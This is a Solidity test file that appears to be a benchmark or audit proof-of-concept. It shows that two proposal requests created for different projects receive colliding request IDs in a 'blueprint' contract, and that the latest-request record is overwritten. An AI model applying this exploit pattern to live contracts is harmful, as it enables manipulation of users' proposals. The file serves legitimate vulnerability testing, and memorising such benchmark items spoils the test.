// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xBEEF);
        bytes32 pid1 = keccak256("proposal-pid-1");
        bytes32 pid2 = keccak256("proposal-pid-2");
        string memory recParam = "eyJ0eXBlIjoiREEifQ==";
        string memory url1 = "https://solver-a.example";
        string memory url2 = "https://solver-b.example";

        vm.startPrank(user);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, recParam, url1);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, recParam, url2);
        vm.stopPrank();

        assertEq(req1, req2, "proposal request IDs should collide across projects");
        assertEq(blueprint.getLatestProposalRequestID(user), req1, "latest proposal request overwritten");

        (, bytes32 stored1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(pid2);
        assertEq(stored1, req1, "project 1 stores colliding request ID");
        assertEq(stored2, req2, "project 2 stores colliding request ID");
    }
}
